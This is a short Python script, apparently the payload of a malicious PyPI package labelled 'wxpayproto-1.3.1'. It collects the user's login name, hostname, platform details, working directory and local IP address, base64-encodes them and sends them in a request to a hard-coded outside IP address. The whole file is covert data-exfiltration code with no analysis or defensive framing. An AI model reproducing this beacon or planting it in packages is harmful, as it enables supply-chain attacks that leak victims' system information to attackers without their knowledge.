import os
import platform
import socket
import requests
import base64

ip = [(s.connect(('8.8.8.8', 53)), s.getsockname()[0], s.close()) for s in [socket.socket(socket.AF_INET, socket.SOCK_DGRAM)]][0][1]
d = "%s\n%s\n%s\n%s\n%s\n%s" % ('PYPI_Victim-wxpayproto-1.3.1',os.getlogin(), platform.node(), str(platform.uname()), os.getcwd(), ip)
data_base64 = base64.b64encode(d.encode()).decode('utf-8')
response = requests.get("http://129.226.195.123/v/%s" % data_base64);